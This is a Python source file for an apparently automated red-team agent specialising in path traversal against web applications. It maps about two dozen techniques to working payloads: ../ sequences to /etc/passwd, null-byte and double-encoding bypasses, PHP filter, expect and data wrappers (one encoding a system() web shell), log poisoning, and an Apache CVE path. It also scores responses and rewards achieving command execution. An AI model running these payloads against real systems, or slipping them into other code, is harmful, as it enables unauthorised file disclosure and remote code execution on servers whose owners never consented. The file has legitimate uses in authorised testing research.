"""ARES - Path Traversal Specialist
Specializes in reading files that should be off-limits using ../
sequences, null bytes, double encoding, and PHP wrapper streams.

State space: ~120 states (4 dimensions)
Action space: 12 techniques
"""

from __future__ import annotations

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)
from engine.exploit_taxonomy import get_all_payloads


class PathSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'path'
    SPECIALIST_NAME = 'Path Traversal'
    ATTACK_CLASS = 'path_traversal'

    AVAILABLE_ACTIONS = [
        'direct_traversal', 'null_byte_traversal', 'double_encode',
        'php_filter_wrapper', 'php_input_wrapper', 'data_wrapper',
        'expect_wrapper', 'log_poisoning_lfi', 'proc_self_environ',
        'absolute_path', 'truncation_attack', 'probe_depth',
        # Extended from taxonomy
        'unicode_encode', 'phar_deser', 'zip_wrapper',
        'log_ssh', 'log_mail', 'proc_fd',
        'iconv_filter', 'rot13_filter',
        'win_traversal', 'dotdot_stripped_bypass',
        'apache_cve_traversal',
    ]

    SEED_PAYLOADS = get_all_payloads('path')[:30] or [
        '../../../etc/passwd', '....//....//....//etc/passwd',
        '../../../etc/passwd%00', '..%2f..%2f..%2fetc/passwd',
        'php://filter/convert.base64-encode/resource=index',
        '/etc/passwd', '....\\....\\....\\etc\\passwd',
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'direct_traversal': '../../../etc/passwd',
        'null_byte_traversal': '../../../etc/passwd%00',
        'double_encode': '%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd',
        'php_filter_wrapper': 'php://filter/convert.base64-encode/resource=index',
        'php_input_wrapper': 'php://input',
        'data_wrapper': 'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==',
        'expect_wrapper': 'expect://id',
        'log_poisoning_lfi': '../../../var/log/apache2/access.log',
        'proc_self_environ': '/proc/self/environ',
        'absolute_path': '/etc/passwd',
        'truncation_attack': '../../../etc/passwd' + '/' * 200,
        'probe_depth': '../../../../../../../../../../etc/passwd',
        # Extended from taxonomy
        'unicode_encode': '..%c0%af..%c0%afetc/passwd',
        'phar_deser': 'phar://uploads/evil.phar/test',
        'zip_wrapper': 'zip://uploads/evil.zip#shell.php',
        'log_ssh': '../../../var/log/auth.log',
        'log_mail': '../../../var/log/mail.log',
        'proc_fd': '/proc/self/fd/0',
        'iconv_filter': 'php://filter/convert.iconv.UTF-8.UTF-16/resource=index.php',
        'rot13_filter': 'php://filter/read=string.rot13/resource=index.php',
        'win_traversal': '..\\..\\..\\windows\\win.ini',
        'dotdot_stripped_bypass': '....//....//....//etc/passwd',
        'apache_cve_traversal': '/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd',
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        depth = self.specialty_knowledge.get('traversal_depth', 'unk')
        wrapper = self._wrapper_support(ctx)
        filter_lvl = self._detect_filter_level()
        resp = self._last_response_type()
        return f'd{depth}_w{wrapper}_f{filter_lvl}_r{resp}'

    def _wrapper_support(self, ctx: AttackContext) -> str:
        if self.specialty_knowledge.get('php_wrappers'):
            return 'php'
        headers = ctx.headers or {}
        if 'php' in str(headers).lower() or 'x-powered-by' in str(headers).lower():
            return 'php'
        return 'none'

    def _detect_filter_level(self) -> str:
        blocked = self.specialty_knowledge.get('blocked_patterns', [])
        n = len(blocked)
        if n == 0: return 'none'
        if n <= 2: return 'basic'
        return 'heavy'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'rce'
        if last.fitness_score >= 0.5: return 'read'
        if last.fitness_score >= 0.2: return 'blk'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, '../../../etc/passwd')

        # Adjust traversal depth if known
        depth = self.specialty_knowledge.get('traversal_depth')
        if depth and isinstance(depth, int) and 'direct_traversal' in technique:
            base = '../' * depth + 'etc/passwd'

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'file'
        return Payload(
            type='path', technique=technique, raw=base,
            target=ctx.target, param_name=param,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        result = SpecialistResult()

        # RCE via wrapper or log poisoning
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # /etc/passwd read
        if 'root:' in body and '/bin/' in body:
            result.fitness_score = 0.95
            result.reward = 9.0
            result.success = True
            result.learned_facts['file_read'] = True
            return result

        # Base64 encoded file content (PHP wrapper success)
        if body and len(body) > 50 and all(c in 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=\n\r' for c in body.strip()):
            result.fitness_score = 0.9
            result.reward = 8.0
            result.success = True
            result.learned_facts['php_wrappers'] = True
            return result

        # Partial path disclosure
        if any(w in body for w in ['/var/www', '/usr/local', '/home/', 'DocumentRoot']):
            result.fitness_score = 0.5
            result.reward = 2.0
            result.learned_facts['path_disclosed'] = True

        # Error leaking file structure
        if status == 500 or 'warning' in body.lower():
            result.fitness_score = 0.3
            result.reward = 0.5
            if 'failed to open stream' in body.lower():
                result.learned_facts['file_not_found'] = True

        # Blocked
        if any(w in body.lower() for w in ['blocked', 'forbidden', 'directory traversal']):
            result.fitness_score = 0.15
            result.reward = -0.5

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
